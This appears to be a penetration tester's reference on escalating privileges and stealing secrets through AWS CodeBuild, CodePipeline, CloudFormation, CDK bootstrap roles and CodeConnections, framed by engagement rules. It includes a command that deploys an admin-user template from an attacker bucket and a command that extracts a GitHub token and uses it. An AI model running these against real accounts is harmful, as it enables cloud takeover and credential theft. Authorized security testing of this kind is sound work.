
# Cloud AWS Build & Deploy Pipeline Services

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
modifying a function's code, a running task, or a build/stack definition is
disruptive (redeploy,
interrupted requests, broken pipeline) — read-only first (`get-function`,
`describe-task-definition`, `describe-stacks`, buildspec/history). Using a stolen
role's credentials *outside the resource that issued them* triggers most
cloud-native detection — see `references/security-detection-logging.md`.

## Build/deploy pipeline services

Enumerate first (`list-projects`/`batch-get-projects`, `list-pipelines`,
`list-stacks`/`describe-stacks`) and check for `iam:PassRole`.

**CodeBuild.** `codebuild:StartBuild`/`StartBuildBatch` alone lets you
supply a `--buildspec-override` that runs arbitrary commands under the
project's existing service role — no `iam:PassRole` needed if you're not
choosing a new role. With `iam:PassRole` + `CreateProject`/`UpdateProject`
+ a start permission, escalate to *any* role you can pass by standing up
your own project. Even without buildspec control,
`--environment-variables-override` on `StartBuild` is often enough on its
own — redirect an artifact-upload bucket to exfiltrate secrets, or abuse
language-runtime env vars (Python's `PYTHONWARNINGS`+`BROWSER` trick, the
same one covered under Lambda) to get command execution purely through
env-var injection. If the project's `buildspec.yml` lives in S3 or a git
repo you have write access to, editing it directly gets the same result
without touching the CodeBuild API at all. Configured source-provider
credentials (GitHub/GitLab/Bitbucket tokens) are opaque via the API
(`list-source-credentials` returns the secret's ARN, not its value) but
leak in-band: an undocumented CodeBuild metadata endpoint hands them out to
any running build's process with no elevated privilege required, or
classic MITM via a custom Docker image / `insecureSsl=true` +
`http_proxy`/`https_proxy` env vars intercepts them off the wire during a
source checkout. Weak webhook `ACTOR_ACCOUNT_ID`/`HEAD_REF`/`FILE_PATH`
filters (unanchored regexes, disabled PR-comment approval) let an
external, unauthenticated GitHub user get their pull request built inside
a privileged project — full supply-chain compromise from outside the AWS
account.

**CodePipeline.** `iam:PassRole` + `codepipeline:CreatePipeline` (plus
`codebuild:CreateProject` to supply a malicious build stage) escalates to
whatever role you attach to the pipeline. `codepipeline:PollForJobs` is a
quieter primitive: any principal that can poll pipeline jobs gets back
temporary S3 credentials for the pipeline's artifact bucket, plus any
secret values configured on the action — no privileged pipeline
modification needed.

**CodeStar.** The service is retired and the `codestar:CreateProject`
escalation is gone. Roles and policies CodeStar
generated can outlive it: read them as ordinary grants. **CodeStar
Connections** (the source-provider OAuth links) is a different service: it is
CodeConnections (`codeconnections:*`), covered below.

**CloudFormation.** `iam:PassRole` + `cloudformation:CreateStack` (or `UpdateStack`, or
`CreateChangeSet`+`ExecuteChangeSet`) deploys a template that runs
entirely under a service role you pass — a template that creates an admin
IAM user/access key and surfaces the secret via stack `Outputs` is enough
for full privesc:

```bash
aws cloudformation create-stack --stack-name privesc \
  --template-url https://attacker-bucket.s3.amazonaws.com/admin-user.json \
  --role-arn <role-to-abuse> --capabilities CAPABILITY_IAM
aws cloudformation describe-stacks --stack-name privesc   # read the AccessKey/SecretKey Outputs
```

`cloudformation:SetStackPolicy` is a smaller lever that grants yourself
`UpdateStack` rights over a stack you don't otherwise control, opening the
same path. If AWS CDK is in play, the bootstrap `CDKToolkit` stack's
`cfn-exec`/`deploy`/`file-publishing` roles (predictable names:
`cdk-hnb659fds-<role>-<account>-<region>`) trust whatever's listed in the
stack's `TrustedAccounts` parameter — an attacker-controlled trusted
account can deploy arbitrary templates through them, and updating that
parameter to include an attacker account is itself a durable persistence
mechanic. Any
CloudFormation-managed resource that's modified **outside** the stack
stays drifted until someone runs drift detection and remediation.

CDK bootstrap version and a missing staging bucket: `references/storage-data.md`, "Service buckets under guessable names".

## CodeConnections

**Assumption:** a project or pipeline that names one repository reaches only that one.
**Signal:** `codeconnections:UseConnection` or `codeconnections:GetConnectionToken` (or the `codestar-connections:` twins) on a build, pipeline or app role.
**Where:** `aws codeconnections list-connections`; role policies; CodeBuild sources using a connection; a CodePipeline source with output format `CODEBUILD_CLONE_REF` ("Full clone"), whose build role holds `UseConnection` and gets the git remote `https://codestar-connections.<region>.amazonaws.com/git-http/<account>/<region>/<connection-id>/<org>/<repo>.git`; a CodeBuild GitLab source and SageMaker Unified Studio, with the same path on `codeconnections.<region>.amazonaws.com`.

**Through the git proxy**

**Test:**
- Read the policy first: `UseConnection` without `FullRepositoryId` (or `OwnerId`, `RepositoryName`) reaches the repositories of the whole app installation; `ProviderAction` and `ProviderPermissionsRequired` limit only what may be done there.
- With sign-off for a build, pull a second repository, named in the sign-off, through the same remote (`git init`, `git remote add`, `git pull`; `git clone` may hang).
- The same grant may answer undocumented `ListOwners`, `ListRepositories`, `CreateRepository` and `DeleteRepository` calls: list only.

**Proof:** a repository the project does not name is listed or pulled.
**Not it:** a `CODE_ZIP` source (the build role needs no connection); an OAuth-app or personal-token source; a grant pinned with `FullRepositoryId`.

**The provider token (GitHub, Bitbucket)**

`GetConnectionToken` takes no repository or action condition, only `aws:ResourceTag` on the connection.
**Test:** in an approved build of a CodeBuild project whose own source is GitHub or Bitbucket through a connection, with `git-credential-helper: yes` under `env`, take the app's token into a variable, never into the build log, and make one read call:

```bash
T=$(printf 'protocol=https\nhost=github.com\npath=<org>/<repo>.git\n\n' | git credential fill | sed -n 's/^password=//p')   # the path is the project's own source; the helper refuses another
curl -s -H "Authorization: Bearer $T" https://api.github.com/installation/repositories | jq -r '.repositories[].full_name'   # ghs_ token; for a ghu_ one: /user/installations, then /user/installations/<id>/repositories
```

**Proof:** repositories outside the project's source are listed. `.permissions` can read `false` for an app's token whatever its rights: take those from the app's installation page.
**Siblings:** App Runner keeps connections of its own through the same provider apps (`aws apprunner list-connections`). Provider logs name the AWS connector app, not the AWS caller; CloudTrail records the `UseConnection` or `GetConnectionToken` call.

**Pending and tagged connections**

**Assumption:** only the connection's owner chooses the provider installation behind its ARN and the grants its tags open.
**Signal:** `PENDING` in `list-connections` (one made by CLI or CloudFormation stays so until a console user completes it, choosing the installation); `codeconnections:UpdateConnectionInstallation` (narrowed by `codeconnections:InstallationId`) with `StartOAuthHandshake` on a role; a grant conditioned on `aws:ResourceTag` whose holder also has `codeconnections:TagResource` on connections, with no tag condition on that action.
**Test:** read the statuses and policies. On a client, complete no handshake and tag no connection. On a connection of your own, complete it in the console with an installation of yours, then test whether the same rights re-bind it once `AVAILABLE`; tag it to meet the condition and repeat the refused call for a few minutes.
**Proof:** the connection serves the installation the holder chose, or the call refused before the tag passes after it.

## Next steps

- Sibling surfaces → `references/containers-ecs-ecr.md`, `references/serverless-containers.md`
- Broader cross-service chaining: see `references/serverless-containers.md`'s Next steps.
